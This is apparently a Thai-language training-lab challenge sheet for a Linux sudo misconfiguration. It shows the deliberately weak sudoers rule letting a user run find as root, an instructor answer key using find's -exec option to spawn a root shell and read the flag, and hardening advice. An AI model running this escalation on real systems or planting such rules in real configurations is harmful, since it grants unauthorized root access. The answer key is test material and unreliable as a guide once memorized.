# sudo-misconfig — sudo ตั้งค่าพลาด (OS / Linux)

**วิธีเข้าถึง:** Terminal บนหน้า lab หรือ SSH (`ssh player@<IP> -p <PORT>`)

## สถานการณ์
ผู้ดูแลระบบอยากให้ผู้ใช้ `player` ค้นหาไฟล์ log ได้สะดวกโดยไม่ต้องขอรหัส root
เลยเพิ่มกฎ sudo ให้รัน `find` ในฐานะ root ได้โดยไม่ต้องใส่รหัสผ่าน
แต่ `find` มีตัวเลือก `-exec` ที่สั่งรันโปรแกรมอื่นได้ -> ได้ shell สิทธิ์ root

## ตั้งค่าในระบบ (ไม่ได้ bake ไว้ใน image)
entrypoint.sh เขียนกฎนี้ **เฉพาะ container ที่ CHALLENGE_ID=sudo-misconfig** เท่านั้น:

    player ALL=(root) NOPASSWD: /usr/bin/find

ด่านอื่นจึงใช้ sudo เป็นทางลัดไม่ได้ (Lab Manager ส่ง CHALLENGE_ID มาทาง env)

## เฉลย (สำหรับผู้สอน)
```bash
sudo -l                                   # เห็นว่ารัน /usr/bin/find เป็น root ได้
sudo find . -exec /bin/sh \; -quit        # ได้ root shell
whoami                                    # root
cat /root/flag.txt
```

## วิธีป้องกัน
- อย่าให้สิทธิ์ sudo กับโปรแกรมที่สั่งรันคำสั่งอื่นได้ (find, vim, less, awk, python ฯลฯ — ดู GTFOBins)
- ให้สิทธิ์แบบเจาะจงคำสั่ง+อาร์กิวเมนต์ หรือเขียนสคริปต์ห่อที่ทำงานเดียว แล้วให้ sudo เฉพาะสคริปต์นั้น
- ใช้หลัก least privilege และตรวจไฟล์ /etc/sudoers.d/ เป็นประจำ
